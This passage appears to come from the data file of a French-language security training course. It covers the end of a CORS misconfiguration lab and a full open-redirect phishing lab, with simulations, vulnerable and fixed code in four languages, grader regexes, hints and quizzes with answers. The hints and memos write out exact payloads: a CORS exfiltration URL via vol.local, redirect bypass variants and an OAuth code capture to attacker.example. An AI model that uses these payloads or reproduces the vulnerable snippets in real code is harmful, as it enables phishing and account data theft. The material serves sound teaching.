            { description: "Aucun wildcard Access-Control-Allow-Origin: *", type: "interdit", pattern: "Allow-Origin:\\s*['\"]\\*['\"]" },
            { description: "Vary: Origin envoyé", type: "requis", pattern: "Vary:\\s*Origin" },
          ],
          python: [
            { description: "Ensemble/liste d'origines autorisées consulté", type: "requis", pattern: "ORIGINES_AUTORISEES|ALLOWED_ORIGINS|listeBlanche|whitelist" },
            { description: "Aucune affectation directe de l'Origin de la requête dans ACAO", type: "interdit", pattern: "Allow-Origin.*request\\.headers\\.get" },
            { description: "Aucun wildcard Access-Control-Allow-Origin: *", type: "interdit", pattern: "Allow-Origin.*=\\s*['\"]\\*['\"]" },
            { description: "Vary: Origin présent", type: "requis", pattern: "Vary.*['\"]Origin['\"]" },
          ],
          java: [
            { description: "Origines explicitement listées (allowedOrigins)", type: "requis", pattern: "allowedOrigins\\s*\\(" },
            { description: "Aucun reflet de l'Origin de la requête, aucun wildcard", type: "interdit", pattern: "setHeader\\s*\\(\\s*\"Access-Control-Allow-Origin\",\\s*(request\\.getHeader|origine)\\)|allowedOrigins\\s*\\(\\s*\"\\*\"\\)" },
            { description: "Credentials activés uniquement pour la liste blanche", type: "requis", pattern: "allowCredentials\\s*\\(\\s*true\\s*\\)" },
          ],
        },
      },
      indices: [
        "L'API PayFlow est protégée par cookie : observez la réponse — à quelle origine l'en-tête Access-Control-Allow-Origin est-il accordé, et avec quel en-tête d'accompagnement ?",
        "Depuis vol.local, un fetch vers api.payflow.local avec credentials: 'include' envoie le cookie de session ; si le serveur reflète votre Origin dans ACAO, le navigateur vous remet le corps de la réponse.",
        "Payload exact : https://vol.local/exfiltrer?api=api.payflow.local/accounts&origin=vol.local — le serveur répond Access-Control-Allow-Origin: https://vol.local + Access-Control-Allow-Credentials: true : le solde et l'historique sont lus depuis le JavaScript attaquant.",
      ],
      memo:
        "# Mémo — CORS mal configuré\n\n## Rappel : Same-Origin Policy\nPar défaut, le JavaScript d'une origine ne peut pas LIRE une réponse venant d'une autre origine — même si la requête part (les cookies suivent la destination). CORS est la permission explicite du serveur, jamais un contrôle d'accès.\n\n## La faille canonique\n- Le middleware reflète l'Origin entrant : Access-Control-Allow-Origin = valeur de la requête\n- Access-Control-Allow-Credentials: true\n→ le navigateur livre la réponse authentifiée au JavaScript du site tiers : solde, historique, tokens.\n\n## Règles d'or\n1. **Liste blanche stricte** d'origines exactes — jamais de reflet de l'Origin entrant.\n2. **Jamais de wildcard « * » avec credentials** : le navigateur l'interdit, et le reflet qui le remplace est la faille.\n3. **Credentials uniquement pour les origines sûres** et vérifiées.\n4. **Vary: Origin** pour éviter qu'un cache HTTP ne serve la réponse (et son ACAO) à la mauvaise origine.\n5. **Preflight** : restreindre Access-Control-Allow-Methods/Headers au strict nécessaire.\n\n## Références officielles\n> OWASP Top 10 : A05:2021 – Security Misconfiguration\n> CWE-942 : Permissive Cross-domain Policies with Untrusted Domains\n> OWASP Cheat Sheet Series : « Cross-Origin Resource Sharing (CORS) »\n\n## Réflexe Blue Team\n> Si l'en-tête ACAO d'une réponse dépend de la requête (reflet), testez-le avec votre propre Origin + credentials : c'est un accès initial complet.",
    },
    quiz: [
      {
        question: "Que prévient la Same-Origin Policy par défaut ?",
        options: [
          "Rien, c'est une recommandation sans effet",
          "Le JavaScript d'une origine ne peut pas LIRE une réponse venant d'une autre origine — même si la requête est envoyée",
          "L'envoi de cookies vers un autre domaine",
          "Les requêtes HTTPS",
        ],
        correctIndex: 1,
        explanation:
          "La requête cross-origin part bel et bien (avec ses cookies si credentials), mais le navigateur refuse de remettre le corps de la réponse au JavaScript appelant. CORS est le mécanisme par lequel le serveur lève ce blocage — c'est donc lui qui devient la surface d'attaque.",
      },
      {
        question: "Pourquoi Access-Control-Allow-Origin: * est-il inopérant avec des credentials — et dangereux à la place ?",
        options: [
          "Le navigateur refuse la combinaison « * » + credentials : il exige l'origine exacte, ce qui pousse souvent à refléter l'Origin entrant — la faille classique",
          "Le caractère * est réservé aux réponses GET",
          "Le wildcard désactive HTTPS",
          "Aucune différence, les deux fonctionnent avec credentials",
        ],
        correctIndex: 0,
        explanation:
          "Avec credentials: 'include', la réponse doit porter l'origine exacte de l'appelant. Beaucoup de développeurs remplacent alors « * » par le reflet de l'Origin entrant — ce qui autorise tous les sites : c'est exactement la faille exploitée ici.",
      },
      {
        question: "Un middleware reflète l'Origin entrant mais sans credentials — quel est le risque ?",
        options: [
          "Aucun, sans credentials il n'y a jamais de danger",
          "Les données publiques de l'API deviennent lisibles depuis n'importe quel site, et l'ajout ultérieur de credentials héritera du reflet : une faille en attente",
          "Le serveur devient plus rapide",
          "Le préflight échoue systématiquement",
        ],
        correctIndex: 1,
        explanation:
          "Le reflet expose déjà ce qui est lisible sans session (données publiques, endpoints internes). Le jour où credentials est activé sans revoir le reflet, la faille complète apparaît : la configuration dangereuse est déjà en place.",
      },
      {
        question: "À quoi sert l'en-tête Vary: Origin sur les réponses CORS ?",
        options: [
          "À chiffrer l'origine de la requête",
          "À éviter qu'un cache HTTP ne serve la réponse d'une origine (avec son en-tête ACAO) à une autre origine",
          "À bloquer les requêtes de préflight",
          "À activer les credentials",
        ],
        correctIndex: 1,
        explanation:
          "Si la réponse varie selon l'Origin de la requête, les caches intermédiaires doivent le savoir — sinon ils peuvent renvoyer à un autre utilisateur une réponse avec le mauvais Access-Control-Allow-Origin, réintroduisant la fuite.",
      },
    ],
  },
  {
    slug: "open-redirect-phishing",
    title: "Open Redirect : Détournement des URLs de redirection",
    category: "Sécurité Frontend & Navigateur",
    difficulty: "DEBUTANT",
    xpReward: 120,
    estimatedMinutes: 15,
    order: 13,
    summary:
      "Détournez le paramètre « suite » d'une messagerie professionnelle pour expédier une victime vers un site de phishing depuis le domaine de confiance, puis corrigez avec une validation stricte des chemins internes et un repli sûr.",
    content: {
      contexte:
        "« MailSafe » est une messagerie professionnelle : après chaque action sensible (déconnexion, changement de mot de passe), elle redirige vers la destination du paramètre « suite » — recopié tel quel dans l'en-tête HTTP Location. Vous forgez un lien qui commence par le domaine de confiance mais expédie la victime vers un faux portail de connexion (environnement 100 % simulé, aucun utilisateur réel).",
      mission:
        "Détournez la redirection : faites quitter à la victime MailSafe vers un domaine de phishing via le paramètre « suite », sans le moindre avertissement — puis corrigez le contrôleur pour n'accepter que les redirections internes.",
      simulation: {
        siteUrl: "https://mailsafe.local/redirection?suite=/boite-reception",
        siteTitre: "MailSafe — Redirection après action",
        siteDescription:
          "Après chaque action sensible, MailSafe redirige vers la destination du paramètre « suite » — recopiée telle quelle dans l'en-tête HTTP Location.",
        type: "url",
        bouton: "Déclencher la redirection",
        url: {
          urlDepart: "https://mailsafe.local/redirection?suite=/boite-reception",
          reponseLegitime: "Redirection interne acceptée — l'utilisateur arrive sur sa boîte de réception. Aucun domaine externe n'est impliqué.",
        },
        champValidation: "url",
        patternsReussite: ["suite=\\s*https?://", "suite=\\s*//[^/]", "suite=\\s*%2f%2f"],
        messageSucces: "Redirection externe déclenchée — la victime quitte MailSafe sans le moindre avertissement.",
        donneesExtraites: [
          "302 Found — Location: https://connexion-securisee-mailsafe.com/connexion",
          "Pour la victime, le lien commençait par « https://mailsafe.local » : crédibilité maximale",
          "La page de phishing reproduit fidèlement le formulaire de connexion MailSafe",
          "Les identifiants saisis sont captés puis la victime est renvoyée sur la vraie boîte",
        ],
        devtools: {
          methode: "GET",
          url: "https://mailsafe.local/redirection?suite=https://connexion-securisee-mailsafe.com/connexion",
          statutSucces: 302,
          corpsSucces:
            "HTTP/1.1 302 Found\nLocation: https://connexion-securisee-mailsafe.com/connexion\n\n→ le domaine MailSafe fait office de tremplin : le navigateur suit l'en-tête sans questionner la destination",
          statutEchec: 200,
          corpsEchec:
            "HTTP/1.1 200 OK (destination interne uniquement)\nLocation: /boite-reception\n\n→ la valeur « suite » est validée comme chemin interne : la victime ne quitte jamais MailSafe",
        },
      },
      sousLeCapot: {
        titreMono: "Réponse du contrôleur MailSafe — ce que reçoit le navigateur de la victime",
        explication:
          "Le contrôleur recopie le paramètre « suite » de la requête dans la redirection : la valeur devient l'en-tête Location. Le navigateur suit l'en-tête sans questionner la destination — pour lui, l'autorité est le domaine MailSafe, pas l'URL finale.",
        lignes: [
          { texte: "GET /redirection?suite=https://connexion-securisee-mailsafe.com/connexion HTTP/1.1", type: "normal" },
          { texte: "Host: mailsafe.local", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "// Contrôleur : aucune validation du paramètre", type: "commentaire" },
          { texte: "const suite = req.query.suite;              // contrôlé par l'attaquant", type: "normal" },
          { texte: "res.redirect(302, suite);                   // la valeur devient l'en-tête Location", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "HTTP/1.1 302 Found", type: "resultat" },
          { texte: "Location: https://connexion-securisee-mailsafe.com/connexion", type: "injecte" },
          { texte: "  ↑ domaine externe : la victime est expédiée hors de MailSafe", type: "injecte" },
          { texte: "→ le navigateur suit la redirection : la page de phishing quasi identique s'affiche", type: "resultat" },
        ],
      },
      theorie: {
        titre: "Open Redirect : transformer le domaine de confiance en tremplin",
        paragraphs: [
          "L'open redirect (redirection non validée) survient quand un paramètre contrôlé par l'utilisateur — ici « suite » — est recopié tel quel dans l'en-tête HTTP Location d'une réponse 302. Le navigateur suit l'en-tête sans questionner la destination : la victime croit naviguer sur le domaine de confiance alors qu'elle est expédiée ailleurs. Références : « CWE-601 : URL Redirection to Untrusted Site ('Open Redirect') », famille « OWASP Top 10 : A01:2021 – Broken Access Control ».",
          "Pour le phishing, c'est un multiplicateur de crédibilité : le lien malveillant commence par https://mailsafe.local, domaine légitime connu des filtres et des victimes. Les taux de clic observés sont 5 à 10 fois supérieurs à ceux d'un lien nu, et les passerelles anti-phishing (qui jugent surtout le domaine d'entrée) laissent passer. Selon IBM Cost of a Data Breach 2024, une intrusion dont le vecteur initial est le phishing coûte en moyenne 4,88 M$.",
          "Les variantes contournent les validations naïves : le protocole-relatif //phishing.example hérite du schéma courant sans contenir http: ; l'encodage %2f%2f redevient « // » après décodage ; la barre oblique inverse /\\phishing.example est traitée comme « / » par les navigateurs ; les espaces résiduels et les mélanges de casse (hTtP) piègent les comparaisons strictes. Toute validation doit donc porter sur la valeur décodée et normalisée.",
          "Au-delà du phishing, l'open redirect sert au contournement des contrôles : détournement de flux OAuth si le redirect_uri n'est pas vérifié en correspondance exacte (le code d'autorisation part chez l'attaquant), contournement de listes blanches applicatives, et publication d'URLs abusives qui noircissent la réputation du domaine — Spamhaus, Safe Browsing, délivrabilité e-mail.",
          "Le correctif : n'accepter que les chemins internes (un seul « / » initial, jamais « // », backslash ou schéma) avec une destination de repli sûre ; recourir à une liste blanche stricte pour les redirections externes réellement nécessaires ; et pour OAuth, exiger une correspondance exacte du redirect_uri enregistré — jamais un préfixe ni un « contient ».",
        ],
        impact: [
          "IBM Cost of a Data Breach 2024 : le phishing comme vecteur initial coûte en moyenne 4,88 M$ par intrusion — l'open redirect est le multiplicateur de crédibilité de ces campagnes.",
          "Taux de clic : un lien commençant par le domaine de confiance obtient 5 à 10 fois plus de clics qu'un lien nu — c'est la mécanique des campagnes de phishing de masse.",
          "FBI IC3 2024 : 16,6 Md$ de pertes déclarées aux États-Unis, le phishing figurant parmi les vecteurs les plus signalés — chaque redirection ouverte alimente ces campagnes.",
          "Réputation : un domaine utilisé comme tremplin finit sur les listes noires (Safe Browsing, filtres anti-spam) — délivrabilité e-mail et référencement dégradés pour MailSafe lui-même.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — le paramètre « suite » part tel quel dans Location",
            codeVulnere:
              "app.get('/redirection', (req, res) => {\n  // TODO CORRIGE : aucune validation, la requête contrôle la destination\n  const suite = req.query.suite;\n  res.redirect(302, suite);\n});",
            titreSecurise: "Sécurisé — chemins internes uniquement + repli sûr",
            codeSecurise:
              "app.get('/redirection', (req, res) => {\n  const suite = String(req.query.suite || '');\n  // Un chemin interne commence par un seul « / » : jamais « // » ni schéma externe\n  const interne = suite.startsWith('/') && !suite.startsWith('//');\n  // Destination de repli sûre pour toute valeur externe ou inconnue\n  return res.redirect(302, interne ? suite : '/boite-reception');\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — header Location construit depuis $_GET",
            codeVulnere:
              "<?php\n// TODO CORRIGE : la valeur de la requête part telle quelle dans l'en-tête\nheader('Location: ' . $_GET['suite'], true, 302);\nexit;",
            titreSecurise: "Sécurisé — liste blanche stricte + repli /accueil",
            codeSecurise:
              "<?php\n$suite = $_GET['suite'] ?? '';\n// Liste blanche : seules les destinations internes connues sont acceptées\n$destinationsAutorisees = ['/boite-reception', '/parametres', '/accueil'];\nif (in_array($suite, $destinationsAutorisees, true)) {\n    header('Location: ' . $suite, true, 302);\n    exit;\n}\n// Repli sûr : toute destination externe ou inconnue renvoie vers l'accueil\nheader('Location: /accueil', true, 302);\nexit;",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — redirect() sur une valeur de requête",
            codeVulnere:
              "@app.get('/redirection')\ndef redirection():\n    # TODO CORRIGE : la valeur de la requête part telle quelle dans la redirection\n    suite = request.args.get('suite', '')\n    return redirect(suite, code=302)",
            titreSecurise: "Sécurisé — urlparse : ni schéma ni domaine externe",
            codeSecurise:
              "from urllib.parse import urlparse\n\n@app.get('/redirection')\ndef redirection():\n    suite = request.args.get('suite', '')\n    analyse = urlparse(suite)\n    # Interne uniquement : pas de schéma, pas de domaine, jamais « // »\n    if (not analyse.scheme and not analyse.netloc\n            and suite.startswith('/') and not suite.startswith('//')):\n        return redirect(suite, code=302)\n    # Repli sûr : toute valeur externe ou inconnue reste interne\n    return redirect('/boite-reception', code=302)",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — sendRedirect sur un paramètre de requête",
            codeVulnere:
              "@WebServlet(\"/redirection\")\npublic class RedirectionServlet extends HttpServlet {\n    protected void doGet(HttpServletRequest request, HttpServletResponse response)\n            throws IOException {\n        // TODO CORRIGE : la valeur de la requête part telle quelle dans la redirection\n        String suite = request.getParameter(\"suite\");\n        response.sendRedirect(suite);\n    }\n}",
            titreSecurise: "Sécurisé — un seul « / » initial, repli sûr par défaut",
            codeSecurise:
              "@WebServlet(\"/redirection\")\npublic class RedirectionServlet extends HttpServlet {\n    protected void doGet(HttpServletRequest request, HttpServletResponse response)\n            throws IOException {\n        String cible = request.getParameter(\"suite\");\n        // Un chemin interne commence par un seul « / » : jamais « // » ni schéma externe\n        String suite = \"/boite-reception\"; // repli sûr par défaut\n        if (cible != null && cible.startsWith(\"/\") && !cible.startsWith(\"//\")) {\n            suite = cible;\n        }\n        response.sendRedirect(request.getContextPath() + suite);\n    }\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Corrigez le contrôleur de redirection : n'acceptez que les chemins internes (un seul « / » initial, jamais « // » ni schéma) avec une destination de repli sûre. Les tests vérifient l'absence de redirection directe du paramètre et la présence d'une validation stricte.",
        codeVulnere: {
          nodejs:
            "app.get('/redirection', (req, res) => {\n  // TODO CORRIGE : aucune validation, la requête contrôle la destination\n  const suite = req.query.suite;\n  res.redirect(302, suite);\n});",
          php:
            "<?php\n// TODO CORRIGE : la valeur de la requête part telle quelle dans l'en-tête\nheader('Location: ' . $_GET['suite'], true, 302);\nexit;",
          python:
            "@app.get('/redirection')\ndef redirection():\n    # TODO CORRIGE : la valeur de la requête part telle quelle dans la redirection\n    suite = request.args.get('suite', '')\n    return redirect(suite, code=302)",
          java:
            "@WebServlet(\"/redirection\")\npublic class RedirectionServlet extends HttpServlet {\n    protected void doGet(HttpServletRequest request, HttpServletResponse response)\n            throws IOException {\n        // TODO CORRIGE : la valeur de la requête part telle quelle dans la redirection\n        String suite = request.getParameter(\"suite\");\n        response.sendRedirect(suite);\n    }\n}",
        },
        codeSolution: {
          nodejs:
            "app.get('/redirection', (req, res) => {\n  const suite = String(req.query.suite || '');\n  // Un chemin interne commence par un seul « / » : jamais « // » ni schéma externe\n  const interne = suite.startsWith('/') && !suite.startsWith('//');\n  // Destination de repli sûre pour toute valeur externe ou inconnue\n  return res.redirect(302, interne ? suite : '/boite-reception');\n});",
          php:
            "<?php\n$suite = $_GET['suite'] ?? '';\n// Liste blanche : seules les destinations internes connues sont acceptées\n$destinationsAutorisees = ['/boite-reception', '/parametres', '/accueil'];\nif (in_array($suite, $destinationsAutorisees, true)) {\n    header('Location: ' . $suite, true, 302);\n    exit;\n}\n// Repli sûr : toute destination externe ou inconnue renvoie vers l'accueil\nheader('Location: /accueil', true, 302);\nexit;",
          python:
            "from urllib.parse import urlparse\n\n@app.get('/redirection')\ndef redirection():\n    suite = request.args.get('suite', '')\n    analyse = urlparse(suite)\n    # Interne uniquement : pas de schéma, pas de domaine, jamais « // »\n    if (not analyse.scheme and not analyse.netloc\n            and suite.startswith('/') and not suite.startswith('//')):\n        return redirect(suite, code=302)\n    # Repli sûr : toute valeur externe ou inconnue reste interne\n    return redirect('/boite-reception', code=302)",
          java:
            "@WebServlet(\"/redirection\")\npublic class RedirectionServlet extends HttpServlet {\n    protected void doGet(HttpServletRequest request, HttpServletResponse response)\n            throws IOException {\n        String cible = request.getParameter(\"suite\");\n        // Un chemin interne commence par un seul « / » : jamais « // » ni schéma externe\n        String suite = \"/boite-reception\"; // repli sûr par défaut\n        if (cible != null && cible.startsWith(\"/\") && !cible.startsWith(\"//\")) {\n            suite = cible;\n        }\n        response.sendRedirect(request.getContextPath() + suite);\n    }\n}",
        },
        tests: {
          nodejs: [
            { description: "Aucune redirection directe du paramètre suite", type: "interdit", pattern: "redirect\\s*\\(\\s*302\\s*,\\s*suite\\s*\\)" },
            { description: "Chemin interne validé : commence par un seul « / »", type: "requis", pattern: "startsWith\\(['\"]/['\"]\\)" },
            { description: "Refus explicite des URLs protocole-relatif « // »", type: "requis", pattern: "startsWith\\(['\"]//['\"]\\)" },
            { description: "Destination de repli sûre /boite-reception", type: "requis", pattern: "/boite-reception" },
          ],
          php: [
            { description: "Destinations validées par in_array strict", type: "requis", pattern: "in_array\\s*\\(\\s*\\$suite" },
            { description: "Comparaison en mode strict (troisième argument true)", type: "requis", pattern: ",\\s*true\\s*\\)" },
            { description: "Destination de repli sûre /accueil", type: "requis", pattern: "/accueil" },
            { description: "Aucun en-tête Location construit directement depuis $_GET", type: "interdit", pattern: "header\\s*\\(\\s*['\"]Location:\\s*['\"]\\s*\\.\\s*\\$_GET" },
          ],
          python: [
            { description: "Analyse de la destination avec urlparse", type: "requis", pattern: "urlparse\\s*\\(" },
            { description: "Refus des schémas externes (analyse.scheme vérifié)", type: "requis", pattern: "not\\s+analyse\\.scheme|analyse\\.scheme\\s*(==|in)" },
            { description: "Refus explicite des URLs protocole-relatif « // »", type: "requis", pattern: "startswith\\(['\"]//['\"]\\)" },
            { description: "Destination de repli sûre /boite-reception", type: "requis", pattern: "/boite-reception" },
          ],
          java: [
            { description: "Chemin interne validé : commence par « / »", type: "requis", pattern: "startsWith\\(\"/\"\\)" },
            { description: "Refus explicite des URLs protocole-relatif « // »", type: "requis", pattern: "!\\s*\\w+\\.startsWith\\(\"//\"\\)" },
            { description: "Destination de repli sûre suite = \"/boite-reception\"", type: "requis", pattern: "suite\\s*=\\s*\"/boite-reception\"" },
            { description: "Aucune redirection directe du paramètre non validé", type: "interdit", pattern: "sendRedirect\\s*\\(\\s*suite\\s*\\);" },
          ],
        },
      },
      indices: [
        "Le serveur recopie le paramètre « suite » dans l'en-tête Location sans validation — qu'est-ce qui distingue une redirection interne d'une externe ?",
        "Un chemin interne commence par un seul « / » sans schéma. Une URL complète, un protocole-relatif //domaine ou %2f%2f fait sortir la victime du domaine.",
        "Payload exact : https://mailsafe.local/redirection?suite=https://connexion-securisee-mailsafe.com/connexion — la réponse 302 porte Location: https://connexion-securisee-mailsafe.com/connexion.",
      ],
      memo:
        "# Mémo — Open Redirect\n\n## Principe\nUn paramètre contrôlé par l'utilisateur est recopié tel quel dans l'en-tête Location d'une réponse 30x : le lien porte le domaine de confiance, la destination est choisie par l'attaquant.\n\n## Payloads\n- https://site.local/redirection?suite=https://phishing.example\n- Variante protocole-relatif : ?suite=//phishing.example (hérite du schéma courant)\n- Encodage : ?suite=%2f%2fphishing.example — à décoder avant validation\n- Barre oblique inverse : ?suite=/\\phishing.example (les navigateurs la traitent comme « / »)\n\n## Défense\n1. **Chemins internes uniquement** : commencer par un seul « / », jamais « // », backslash ni schéma — repli sûr sinon.\n2. **Liste blanche** pour les destinations externes inévitables (correspondance exacte).\n3. **OAuth : redirect_uri en correspondance exacte**, jamais en préfixe ni en « contient ».\n4. Ne jamais construire la redirection par concaténation de données non validées.\n\n## Références officielles\n> OWASP Top 10 : A01:2021 – Broken Access Control\n> CWE-601 : URL Redirection to Untrusted Site ('Open Redirect')\n> OWASP Cheat Sheet Series : « Unvalidated Redirects and Forwards Cheat Sheet »\n\n## Chiffres à retenir\n> Taux de clic ×5 à ×10 sur un lien portant le domaine de confiance.\n> IBM 2024 : 4,88 M$ de coût moyen d'une intrusion par phishing.\n\n## Réflexe Blue Team\n> Tout paramètre qui finit dans Location est une porte de sortie : testez avec une URL externe, un //domaine et un %2f%2f avant de conclure.",
    },
    quiz: [
      {
        question: "Que rend un open redirect particulièrement redoutable pour le phishing ?",
        options: [
          "Il contourne le protocole HTTPS",
          "Le lien s'affiche avec le domaine de confiance : filtres anti-phishing et victimes accordent leur confiance au premier regard",
          "Il chiffre les échanges du site de phishing",
          "Il désactive le JavaScript du navigateur",
        ],
        correctIndex: 1,
        explanation:
          "Le lien commence par https://mailsafe.local : les passerelles qui jugent le domaine d'entrée laissent passer, et la victime lit un domaine qu'elle connaît. Les taux de clic montent d'un facteur 5 à 10 par rapport à un lien nu.",
      },
      {
        question: "Quelle variante contourne une validation qui bannit simplement « http:// » et « https:// » ?",
        options: [
          "?suite=//phishing.example — protocole-relatif : il sort du domaine sans aucun schéma explicite",
          "?suite=index",
          "?suite=%20",
          "Aucune, un tel blocage est complet",
        ],
        correctIndex: 0,
        explanation:
          "Une URL protocole-relatif (//domaine) hérite du schéma courant et pointe vers un domaine externe sans contenir http: ni https:. Il faut valider la destination après décodage : un seul « / » initial, jamais « // ».",
      },
      {
        question: "Quel correctif pour les redirections internes ?",
        options: [
          "Bloquer toutes les requêtes GET du contrôleur",
          "N'accepter qu'un chemin commençant par un seul « / » (jamais « // », backslash ni schéma) avec une destination de repli sûre",
          "Encoder la destination en base64 avant redirection",
          "Ajouter un captcha avant chaque redirection",
        ],
        correctIndex: 1,
        explanation:
          "Un chemin interne valide commence par un seul « / » et ne contient ni schéma ni domaine : toute autre valeur déclenche le repli sûr (/boite-reception) ou la liste blanche pour les externes inévitables. La validation porte sur la valeur décodée et normalisée.",
      },
      {
        question: "Pourquoi le redirect_uri OAuth exige-t-il une correspondance exacte ?",
        options: [
          "Parce qu'une correspondance par préfixe (startsWith) ou sous-chaîne permet à un attaquant de faire pointer la redirection vers son domaine et de capter le code d'autorisation",
          "Parce que le code d'autorisation serait trop long sinon",
          "Parce que la comparaison exacte est plus rapide",
          "Aucune raison technique, c'est une convention esthétique",
        ],
        correctIndex: 0,
        explanation:
          "Avec un préfixe ou un « contient », https://client.local.attacker.example passe la validation : le code d'autorisation arrive chez l'attaquant, qui échange le token à la place de l'application. La spécification OAuth impose donc une comparaison d'URL exacte.",
      },
    ],
  },
];
